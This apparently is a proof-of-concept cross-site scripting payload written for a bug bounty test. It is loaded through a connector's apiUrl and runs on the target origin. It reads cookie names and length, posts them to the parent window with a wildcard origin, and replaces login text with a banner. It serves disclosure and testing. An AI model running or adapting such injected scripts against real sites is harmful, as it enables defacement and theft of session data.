/* Research payload for an authorised bug bounty test.
   Loaded by kr3m-cas2 as its Bild-connector apiUrl. Demonstrates DOM control on that origin. */
(function () {
  var r = {
    marker: "ZQ9-G16", origin: location.origin, domain: document.domain,
    cookieChars: (document.cookie || "").length,
    cookieNames: (document.cookie || "").split(";").map(function (c) { return c.split("=")[0].trim(); }).filter(Boolean)
  };
  try { parent.postMessage({ zq9g16: r }, "*"); } catch (e) {}
  try { window.__zq9g16 = r; } catch (e) {}
  function paint() {
    try {
      document.title = "ZQ9 on " + document.domain;
      var all = document.querySelectorAll("*"), i, el;
      for (i = 0; i < all.length; i++) {
        el = all[i];
        if (el.children.length === 0 && /^(Anmelden|Jetzt registrieren und die Bestenliste erobern!)$/.test((el.textContent || "").trim())) {
          el.textContent = "ZQ9 attacker script runs on " + document.domain +
            " (document.cookie: " + (document.cookie || "").length + " chars)";
          el.setAttribute("style", "background:#b3005e;color:#fff;padding:10px;display:block;font:700 18px/1.3 system-ui");
        }
      }
    } catch (e) {}
  }
  var n = 0, t = setInterval(function () { paint(); if (++n > 16) clearInterval(t); }, 500);
  paint();
})();
